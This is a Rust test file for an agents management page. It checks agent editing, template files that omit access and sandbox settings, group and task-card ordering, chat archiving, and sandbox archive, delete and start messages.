    fn an_agents_model_emoji_and_voice_stay_as_they_were_until_the_person_changes_them() {
        let asked = Rc::new(RefCell::new(Vec::new()));
        let mut app = pages(asked.clone());
        for command in ["catalog", "voices", "configured", "open"] {
            app.host.run_command(&format!("agents_page.{command}"));
        }
        app.frames(30);
        app.host.run_command("agents_page.edit_scout");
        app.frames(30);
        assert_eq!(app.error(), None);
        app.click("role:dialog >> role:button \"Save\"");
        app.frames(20);
        let agent = last_save(&asked)["agent"].clone();
        // Everything its config held is written back, the parts this editor shows nothing of among them.
        assert_eq!(
            agent["config"],
            json!({ "harness": "claude-code", "model": "opus", "reasoning": "high", "sandbox": "workspace-write",
                    "access": "supervised", "plan": true, "modelOptions": { "fast": "on" } }),
            "{agent}"
        );
        assert_eq!((agent["voice"].as_str(), agent["icon"]["emoji"].as_str(), agent["icon"]["hue"].as_str()), (Some("maple"), Some("🔭"), Some("teal")), "{agent}");

        // Back to the default model, full access with it; the emoji taken away leaves the colour.
        app.host.run_command("agents_page.edit_scout");
        app.frames(30);
        more(&mut app);
        press(&mut app, "#agent-edit >> role:button \"Use the default\"");
        press(&mut app, "#agent-edit >> role:button \"Remove emoji\"");
        app.frames(10);
        app.click("role:dialog >> role:button \"Save\"");
        app.frames(20);
        let agent = last_save(&asked)["agent"].clone();
        assert_eq!(agent["config"], json!(""), "{agent}");
        assert_eq!(patch_of(agent.clone(), &AGENT_CLEARED)["config"], Json::Null, "an empty text clears it");
        assert_eq!(agent["icon"], json!({ "hue": "teal" }), "{agent}");

        // Another emoji, picked from the picker.
        app.host.run_command("agents_page.edit_scout");
        app.frames(30);
        app.click("#agent-edit >> role:button \"Choose an emoji\"");
        app.frames(30);
        app.click("#agent-edit-emoji >> role:button \"Grinning face\"");
        app.frames(20);
        assert!(app.find("#agent-edit-emoji").is_none(), "picked, the picker folds away: {}", app.tree());
        app.click("role:dialog >> role:button \"Save\"");
        app.frames(20);
        assert_eq!(app.error(), None);
        assert_eq!(last_save(&asked)["agent"]["icon"], json!({ "emoji": "😀", "hue": "teal" }));
        assert_eq!(warned(&app), Vec::<String>::new());
    }

    #[test]
    fn a_template_file_carries_the_emoji_voice_and_model_and_never_where_the_agent_runs() {
        let asked = Rc::new(RefCell::new(Vec::new()));
        let mut app = pages_in_a_window(asked.clone());
        let desktop = app.desktop.clone().expect("a window");
        let dir = tempfile::tempdir().unwrap();
        let file = dir.path().join("scout.wavex-agent.json");
        for command in ["catalog", "voices", "configured", "open"] {
            app.host.run_command(&format!("agents_page.{command}"));
        }
        app.frames(30);
        app.host.run_command("agents_page.edit_scout");
        app.frames(30);
        more(&mut app);
        desktop.save_to(&file);
        press(&mut app, "role:button \"Save as a template…\"");
        assert!(app.wait_until(|_| file.exists()), "{:?}", app.error());
        app.frames(10);
        let kept: Json = serde_json::from_str(&std::fs::read_to_string(&file).unwrap()).unwrap();
        assert_eq!((kept["emoji"].as_str(), kept["voice"].as_str(), kept["hue"].as_str()), (Some("🔭"), Some("maple"), Some("teal")), "{kept}");
        assert_eq!(kept["model"], json!({ "harness": "claude-code", "id": "opus", "reasoning": "high" }), "{kept}");
        // What it may do unasked is the person's to say, and where it runs is this computer's.
        for never in ["access", "config", "place", "homeDeviceId", "runDeviceId", "sandbox"] {
            assert!(kept.get(never).is_none() && kept["model"].get(never).is_none(), "a template says nothing of {never}: {kept}");
        }
        app.click("role:dialog >> role:button \"Cancel\"");
        app.frames(20);

        // A new agent from that file starts with all of it, on this computer.
        making(&mut app, "");
        more(&mut app);
        desktop.pick([file.clone()]);
        app.click("#agent-edit >> role:button \"From a file…\"");
        assert!(app.wait_until(|app| app.find("#agent-edit >> role:button \"Use the default\"").is_some()), "{:?} {:?}", app.error(), app.texts());
        app.frames(10);
        app.click("role:button \"Create agent\"");
        app.frames(20);
        assert_eq!(app.error(), None);
        let agent = last_save(&asked)["agent"].clone();
        assert_eq!((agent["name"].as_str(), agent["voice"].as_str(), agent["icon"]["emoji"].as_str()), (Some("Scout"), Some("maple"), Some("🔭")), "{agent}");
        assert_eq!(agent["config"], json!({ "harness": "claude-code", "model": "opus", "reasoning": "high", "sandbox": "workspace-write" }), "{agent}");
        assert_eq!((agent["homeDeviceId"].as_str(), agent["place"].as_str()), (Some("mac"), Some("host")), "{agent}");

        // A model this computer doesn't offer and a voice it doesn't have are left out, and said so.
        std::fs::write(
            &file,
            json!({ "kind": "wavex-agent", "version": 1, "name": "Far", "voice": "nobody", "emoji": "🛰️",
                    "model": { "harness": "elsewhere", "id": "big", "reasoning": "high" }, "place": "sandbox", "homeDeviceId": "box" })
            .to_string(),
        )
        .unwrap();
        making(&mut app, "");
        desktop.pick([file.clone()]);
        app.click("#agent-edit >> role:button \"From a file…\"");
        assert!(app.wait_until(|app| has(app, "The template's model was left out")), "{:?} {:?}", app.error(), app.texts());
        app.click("role:button \"Create agent\"");
        app.frames(20);
        let agent = last_save(&asked)["agent"].clone();
        assert_eq!((agent["name"].as_str(), agent["icon"]["emoji"].as_str()), (Some("Far"), Some("🛰️")), "{agent}");
        assert!(agent.get("config").is_none(), "{agent}");
        assert_eq!(agent["voice"], json!(""), "{agent}");
        assert_eq!((agent["homeDeviceId"].as_str(), agent["place"].as_str()), (Some("mac"), Some("host")), "{agent}");
        assert_eq!(warned(&app), Vec::<String>::new());
    }

    #[test]
    fn the_person_renames_colours_orders_adds_and_deletes_groups_in_one_place() {
        let asked = Rc::new(RefCell::new(Vec::new()));
        let mut app = pages(asked.clone());
        app.host.run_command("agents_page.groups");
        app.host.run_command("agents_page.open");
        app.frames(30);
        // The office keeps them in its own menu.
        app.click("#office-more");
        app.frames(20);
        menu_row(&mut app, "Manage groups");
        app.frames(30);
        assert_eq!(app.error(), None);
        // Nobody has ordered them: they stand by their age, each with who is in it.
        let tops: Vec<f32> = ["core", "lab", "ops"].iter().map(|id| app.bounds(&format!("#agents-group-{id}")).y).collect();
        assert!(tops[0] < tops[1] && tops[1] < tops[2], "{tops:?}");
        assert!(has(&mut app, "2 agents") && has(&mut app, "No agents"), "{:?}", app.texts());

        app.fill("role:textbox \"Name of Lab\"", "Research lab");
        app.key(zgx::input::Key::Enter);
        app.frames(20);
        assert_eq!(all(&asked, "roster.save_group"), vec![json!({ "id": "lab", "group": { "name": "Research lab" } })]);

        choose_in(&mut app, "#agents-groups", "Color of Lab", 2);
        assert_eq!(all(&asked, "roster.save_group").len(), 2);
        assert_eq!(all(&asked, "roster.save_group").last(), Some(&json!({ "id": "lab", "group": { "hue": "violet" } })));

        // The first move among groups nobody placed gives each its place, in the order now shown.
        let before = all(&asked, "roster.save_group").len();
        app.click("#agents-groups >> role:button \"Move Ops up\"");
        app.frames(20);
        assert_eq!(
            all(&asked, "roster.save_group")[before..],
            [
                json!({ "id": "core", "group": { "orderKey": "n" } }),
                json!({ "id": "ops", "group": { "orderKey": "t" } }),
                json!({ "id": "lab", "group": { "orderKey": "w" } }),
            ]
        );

        // Once they have places, a move writes the one group moved: Ops, Core team, Lab becomes Ops, Lab, Core team.
        app.host.run_command("agents_page.groups_placed");
        app.frames(20);
        let tops: Vec<f32> = ["ops", "core", "lab"].iter().map(|id| app.bounds(&format!("#agents-group-{id}")).y).collect();
        assert!(tops[0] < tops[1] && tops[1] < tops[2], "{tops:?}");
        let before = all(&asked, "roster.save_group").len();
        app.click("#agents-groups >> role:button \"Move Lab up\"");
        app.frames(20);
        assert_eq!(all(&asked, "roster.save_group")[before..], [json!({ "id": "lab", "group": { "orderKey": "j" } })]);

        // A new group goes after the last one placed.
        app.fill("role:textbox \"New group\"", "Field");
        app.click("#agents-groups >> role:button \"Add group\"");
        app.frames(20);
        let added = all(&asked, "roster.save_group").last().cloned().expect("a group");
        assert!(added["id"].is_null(), "{added}");
        assert_eq!(added["group"], json!({ "name": "Field", "orderKey": "w" }));

        // Deleting says first where its agents go, and only then deletes.
        app.click("#agents-groups >> role:button \"Delete Core team\"");
        app.frames(20);
        assert!(has(&mut app, "Delete Core team? Its 2 agents stay, in no group."), "{:?}", app.texts());
        assert!(all(&asked, "roster.delete_group").is_empty());
        app.click("#agents-group-core >> role:button \"Delete group\"");
        app.frames(20);
        assert_eq!(all(&asked, "roster.delete_group"), vec![json!({ "id": "core" })]);
        app.click("role:dialog >> role:button \"Done\"");
        app.frames(30);
        assert!(!app.shown("#agents-groups"), "{}", app.tree());
        assert_eq!(app.error(), None);
        assert_eq!(warned(&app), Vec::<String>::new());
    }

    /// The todo lane's cards from the top, by their titles.
    fn todo(app: &mut zgx_script::testing::TestApp) -> Vec<String> {
        let mut cards: Vec<(f32, String)> = Vec::new();
        for title in ["Alpha", "Bravo", "Charlie", "Delta", "Draft the summary"] {
            let card = format!("#agents-lane-todo >> role:button \"{title}\"");
            if app.find(&card).is_some() {
                cards.push((app.bounds(&card).y, title.to_owned()));
            }
        }
        cards.sort_by(|a, b| a.0.total_cmp(&b.0));
        cards.into_iter().map(|(_, title)| title).collect()
    }

    fn board(asked: &Rc<RefCell<Vec<(String, Json)>>>) -> zgx_script::testing::TestApp {
        let mut app = pages(asked.clone());
        app.host.run_command("agents_page.ranked");
        app.host.run_command("agents_page.open");
        app.frames(30);
        go(&app, "/tasks");
        app.frames(30);
        assert_eq!(app.error(), None);
        app
    }

    #[test]
    fn a_task_dropped_on_a_card_takes_a_place_there_and_the_cards_nobody_placed_keep_their_order() {
        let asked = Rc::new(RefCell::new(Vec::new()));
        let mut app = board(&asked);
        // The two the person placed, as placed, then the rest by their last word.
        assert_eq!(todo(&mut app), ["Bravo", "Alpha", "Draft the summary", "Delta", "Charlie"]);

        // Onto a card that has a place: one write, a rank between its neighbours'.
        app.drag("#agents-lane-todo >> role:button \"Charlie\"", "#agents-lane-todo >> role:button \"Alpha\"");
        app.frames(20);
        assert_eq!(all(&asked, "roster.set_task"), vec![json!({ "chat": "t-c", "lane": "todo", "rank": "j" })]);

        // Onto one nobody placed: the unplaced card above it gets the place it already shows in, then the task; nothing below is written.
        asked.borrow_mut().clear();
        app.drag("#agents-lane-todo >> role:button \"Charlie\"", "#agents-lane-todo >> role:button \"Delta\"");
        app.frames(20);
        assert_eq!(
            all(&asked, "roster.set_task"),
            vec![json!({ "chat": "t-summary", "rank": "t" }), json!({ "chat": "t-c", "lane": "todo", "rank": "w" })]
        );

        // From another lane onto a card: that lane by hand, and the place before the card.
        asked.borrow_mut().clear();
        app.drag("#agents-lane-done >> role:button \"Tag the build\"", "#agents-lane-todo >> role:button \"Alpha\"");
        app.frames(20);
        assert_eq!(all(&asked, "roster.set_task"), vec![json!({ "chat": "t-tag", "lane": "todo", "rank": "j" })]);

        // Onto a lane itself: the lane, and no place in it.
        asked.borrow_mut().clear();
        app.drag("#agents-lane-todo >> role:button \"Delta\"", "#agents-lane-blocked >> \"Blocked\"");
        app.frames(20);
        assert_eq!(all(&asked, "roster.set_task"), vec![json!({ "chat": "t-d", "lane": "blocked" })]);
        assert_eq!(app.error(), None);
        assert_eq!(warned(&app), Vec::<String>::new());
    }

    #[test]
    fn a_task_moves_from_its_menu_and_from_the_keyboard_without_a_mouse() {
        let asked = Rc::new(RefCell::new(Vec::new()));
        let mut app = board(&asked);
        let delta = "#agents-lane-todo >> role:button \"Delta\"";

        // The card's menu, opened from the keyboard: up one, past a card nobody placed, is the place after the last one placed.
        focus(&mut app, delta);
        app.keys("shift+F10");
        app.frames(20);
        for item in ["Open", "To do", "In progress", "Waiting for you", "Blocked", "Done", "Move up", "Move down"] {
            assert!(app.find(&format!("role:menuitem \"{item}\"")).is_some(), "{item}: {}", app.tree());
        }
        app.click("role:menuitem \"Move up\"");
        app.frames(20);
        assert_eq!(all(&asked, "roster.set_task"), vec![json!({ "chat": "t-d", "lane": "todo", "rank": "t" })]);

        // "Move to" puts it in another lane by hand.
        asked.borrow_mut().clear();
        focus(&mut app, delta);
        app.keys("shift+F10");
        app.frames(20);
        app.click("role:menuitem \"Done\"");
        app.frames(20);
        assert_eq!(all(&asked, "roster.set_task"), vec![json!({ "chat": "t-d", "lane": "done" })]);

        // Alt and an arrow do the same from the card: down past the last card places the ones nobody placed, then it.
        asked.borrow_mut().clear();
        focus(&mut app, delta);
        app.keys("alt+down");
        app.frames(20);
        assert_eq!(
            all(&asked, "roster.set_task"),
            vec![
                json!({ "chat": "t-summary", "rank": "t" }),
                json!({ "chat": "t-c", "lane": "todo", "rank": "w" }),
                json!({ "chat": "t-d", "lane": "todo", "rank": "y" }),
            ]
        );
        asked.borrow_mut().clear();
        app.keys("alt+right");
        app.frames(20);
        assert_eq!(all(&asked, "roster.set_task"), vec![json!({ "chat": "t-d", "lane": "doing" })]);
        // The first card has nowhere to go up to.
        asked.borrow_mut().clear();
        focus(&mut app, "#agents-lane-todo >> role:button \"Bravo\"");
        app.keys("alt+up");
        app.frames(20);
        assert!(all(&asked, "roster.set_task").is_empty(), "{:?}", asked.borrow());
        assert_eq!(app.error(), None);
        assert_eq!(warned(&app), Vec::<String>::new());
    }

    #[test]
    fn an_agents_main_chat_is_archived_and_continued_after_asking_and_a_refusal_is_the_engines_own() {
        let asked = Rc::new(RefCell::new(Vec::new()));
        let refusal = "Scout is in the middle of a turn in its main chat: wait for it to finish, or stop it, and try again";
        let mut app = pages_at("ui/agents_page_fixture.luau", asked.clone(), json!({ "available": false, "apps": [] }), false, move |host, asked| {
            let asked = asked.clone();
            let tries = Rc::new(RefCell::new(0));
            host.async_action("roster.archive_and_continue", move |args| {
                let args = value_json(&args);
                asked.borrow_mut().push(("roster.archive_and_continue".to_owned(), args));
                *tries.borrow_mut() += 1;
                let first = *tries.borrow() == 1;
                async move {
                    if first {
                        Err(refusal.to_owned())
                    } else {
                        Ok(json_value(&json!({ "mainChatId": "scout-main-2", "previousChatId": "scout-main" })))
                    }
                }
            });
        });
        app.host.run_command("agents_page.team");
        app.host.run_command("agents_page.use_office");
        app.host.run_command("agents_page.open");
        app.frames(30);
        app.click("role:button \"Scout, Needs you\"");
        app.frames(30);
        app.click("#agent-more");
        app.frames(20);
        menu_row(&mut app, "Archive main chat and continue");
        app.frames(30);
        assert_eq!(app.error(), None);
        // Asked first, saying what becomes of the chat and of what the agent keeps.
        let body = "The current main chat is archived and can still be read. A new one begins with a note saying where the old one is. Nothing of it is copied over: what Scout keeps for the long run stays in the memory in its folder.";
        assert!(has(&mut app, body), "{:?}", app.texts());
        assert!(all(&asked, "roster.archive_and_continue").is_empty(), "nothing happens before the person says so");

        // The engine refuses while a turn runs there: its words stand in the dialog, which stays open.
        app.click("role:dialog >> role:button \"Archive and continue\"");
        app.frames(30);
        assert_eq!(app.error(), None);
        assert_eq!(all(&asked, "roster.archive_and_continue"), vec![json!({ "id": "scout" })]);
        assert!(has(&mut app, refusal), "{:?}", app.texts());
        assert!(app.find("role:dialog").is_some(), "{}", app.tree());

        // Said again once it may: the new main chat opens.
        app.click("role:dialog >> role:button \"Archive and continue\"");
        app.frames(40);
        assert_eq!(app.error(), None);
        assert_eq!(all(&asked, "roster.archive_and_continue").len(), 2);
        assert!(!has(&mut app, refusal), "{:?}", app.texts());
        let path = app.host.states().into_iter().find(|(n, _)| n.ends_with("shell_route_path")).map(|(_, v)| value_json(&v));
        assert_eq!(path, Some(json!("/session/scout-main-2")), "the new main chat opens");
        assert_eq!(warned(&app), Vec::<String>::new());
    }

    #[test]
    fn archiving_or_deleting_an_agent_in_a_sandbox_says_first_what_becomes_of_its_machine() {
        let asked = Rc::new(RefCell::new(Vec::new()));
        let mut app = pages(asked.clone());
        app.host.run_command("agents_page.boxed_running");
        app.host.run_command("agents_page.use_office");
        app.host.run_command("agents_page.open");
        app.frames(30);
        app.click("role:button \"Boxed, Idle\"");
        app.frames(30);
        assert_eq!(app.error(), None);

        // Archiving stops its machine, so it asks; nothing is archived until the person says so.
        app.click("#agent-more");
        app.frames(20);
        menu_row(&mut app, "Archive");
        app.frames(30);
        assert!(
            has(&mut app, "MacBook Pro stops its Box and keeps everything in it. After you bring the agent back, start the Box again from its page."),
            "{:?}",
            app.texts()
        );
        assert!(all(&asked, "roster.set_archived").is_empty());
        app.click("role:dialog >> role:button \"Archive\"");
        app.frames(30);
        assert_eq!(all(&asked, "roster.set_archived"), vec![json!({ "id": "boxed", "archived": true })]);

        // Deleting takes the machine and its disk, and leaves the folder, which was never in it.
        app.click("#agent-more");
        app.frames(20);
        menu_row(&mut app, "Delete");
        app.frames(30);
        assert!(
            has(&mut app, "MacBook Pro deletes its Box and everything in it. Its chats stay as ordinary chats, and its folder stays on MacBook Pro."),
            "{:?}",
            app.texts()
        );
        app.click("role:dialog >> role:button \"Cancel\"");
        app.frames(30);

        // An agent on the computer itself has no machine to speak of: archived at once, deleted with the words it always had.
        go(&app, "/office");
        app.frames(30);
        app.click("role:button \"Scout, Needs you\"");
        app.frames(30);
        app.click("#agent-more");
        app.frames(20);
        menu_row(&mut app, "Archive");
        app.frames(20);
        assert_eq!(all(&asked, "roster.set_archived").last(), Some(&json!({ "id": "scout", "archived": true })));
        app.click("#agent-more");
        app.frames(20);
        menu_row(&mut app, "Delete");
        app.frames(30);
        assert!(has(&mut app, "Its chats stay as ordinary chats, and its folder stays on its computer."), "{:?}", app.texts());
        assert_eq!(app.error(), None);
        assert_eq!(warned(&app), Vec::<String>::new());
    }

    #[test]
    fn a_sandbox_another_computer_keeps_is_shown_and_started_through_that_computer() {
        let asked = Rc::new(RefCell::new(Vec::new()));
        let mut app = pages(asked.clone());
        app.host.run_command("agents_page.server_up");
        app.host.run_command("agents_page.boxed_away");
        app.host.run_command("agents_page.use_office");
        app.host.run_command("agents_page.open");
        app.frames(30);
        // Far and Lost rest, on the one line those at rest share: it rolls out into their rows under the pointer.
        app.hover("role:button \"2 idle: Far, Lost\"");
        app.frames(10);
        app.click("role:button \"Far, Idle\"");
        assert!(app.wait_until(|app| has(app, "Its Box is stopped")), "{:?} {:?}", app.error(), app.texts());
        assert_eq!(all(&asked, "roster.sandboxes_on").first(), Some(&json!({ "device": "box" })));
        let asks = all(&asked, "roster.sandboxes_on").len();
        app.click("#agent-machine >> role:button \"Start\"");
        app.frames(20);
        assert_eq!(all(&asked, "roster.sandbox_action"), vec![json!({ "device": "sbx-9", "action": "start", "home": "box" })]);
        // Its machines aren't published here, so the computer is asked again how they stand.
        assert!(all(&asked, "roster.sandboxes_on").len() > asks, "{:?}", asked.borrow());

        // A computer whose Wavex runs no sandboxes: a sentence, nothing to press, and nothing asked of it.
        app.host.run_command("agents_page.plain_box");
        app.frames(20);
        assert_eq!(app.error(), None);
        for words in ["It has no Box yet", "devbox can't run Boxes."] {
            assert!(has(&mut app, words), "missing {words}: {:?}", app.texts());
        }
        assert!(app.find("#agent-machine >> role:button").is_none(), "{}", app.tree());

        // One that can't be reached says that, and is no error.
        app.host.run_command("agents_page.server_boxes");
        go(&app, "/office");
        app.frames(30);
        app.hover("role:button \"2 idle: Far, Lost\"");
        app.frames(10);
        app.click("role:button \"Lost, Idle\"");
        assert!(
            app.wait_until(|app| has(app, "build box can't be reached right now, so how its Box stands isn't known.")),
            "{:?} {:?}",
            app.error(),
            app.texts()
        );
        assert!(has(&mut app, "Its Box runs on build box"), "{:?}", app.texts());
        assert!(app.find("#agent-machine >> role:button").is_none(), "{}", app.tree());
        assert_eq!(app.error(), None);
        assert_eq!(warned(&app), Vec::<String>::new());
    }

    /// "Create your chief" in an office with no chief opens the editor on the chief's template: its name, its role and instructions, and the chief's switch on. "Hire" beside a chief alone opens it blank.
    #[test]
    fn create_your_chief_starts_the_editor_from_the_chief_template() {
        let editor_text = |app: &mut zgx_script::testing::TestApp| -> String {
            let at = app.find("#agent-edit").unwrap_or_else(|| panic!("no editor:\n{}", app.tree()));
            let options = zgx_script::driver::TreeOptions { budget: 100_000, ..Default::default() };
            let (lines, hidden) = zgx_script::driver::tree_lines(&app.ui, &app.handle, Some(at), &options);
            zgx_script::driver::tree_lines_text(&lines, hidden)
        };
        let mut app = pages(Default::default());
        assert!(app.host.run_command("agents_page.studio_no_chief"));
        app.host.run_command("agents_page.open");
        app.frames(40);
        app.click("role:button \"Create your chief\"");
        app.frames(30);
        assert_eq!(app.error(), None);
        let text = editor_text(&mut app);
        assert!(text.contains("Runs the team and hands out work"), "{text}");
        let chief = text.lines().find(|l| l.contains("switch") && l.contains("\"Chief")).unwrap_or_else(|| panic!("no chief switch:\n{text}"));
        assert!(chief.contains("checked"), "{chief}");

        let mut app = pages(Default::default());
        assert!(app.host.run_command("agents_page.studio_solo"));
        app.host.run_command("agents_page.open");
        app.frames(40);
        app.click("#add-agent");
        app.frames(30);
        let text = editor_text(&mut app);
        assert!(!text.contains("Runs the team and hands out work"), "{text}");
        assert_eq!(app.error(), None);
    }

    /// A page opened while the composer had focus (from the palette, a shortcut, a command: no click to say it was the pointer) takes focus itself: the composer leaves with the chat, and focus falling back would land on the title bar's "Toggle sidebar", ringed and showing its tooltip.
    #[test]
    fn a_page_opened_from_the_chat_lights_nothing_in_the_title_bar() {
        let mut app = pages(Default::default());
        app.host.run_command("agents_page.nav");
        app.frames(30);
        let toggle = app.find("role:button \"Toggle sidebar\"").expect("the title bar's toggle");
        let before = app.ui.input.focused();
        assert!(before.is_some() && before != Some(toggle), "the composer has focus first");
        for path in ["/tasks", "/office", "/devices", "/agent/theo/profile", "/office/needs"] {
            go(&app, path);
            app.frames(40);
            let now = app.ui.input.focused();
            assert_ne!(now, Some(toggle), "{path}: focus fell back to the title bar");
            assert_eq!(now, app.find(".agents-page-focus"), "{path}: the page holds focus");
            assert!(app.find("role:tooltip").is_none(), "{path}: no tooltip opens\n{}", app.tree());
        }
        assert_eq!(app.error(), None);
    }
}
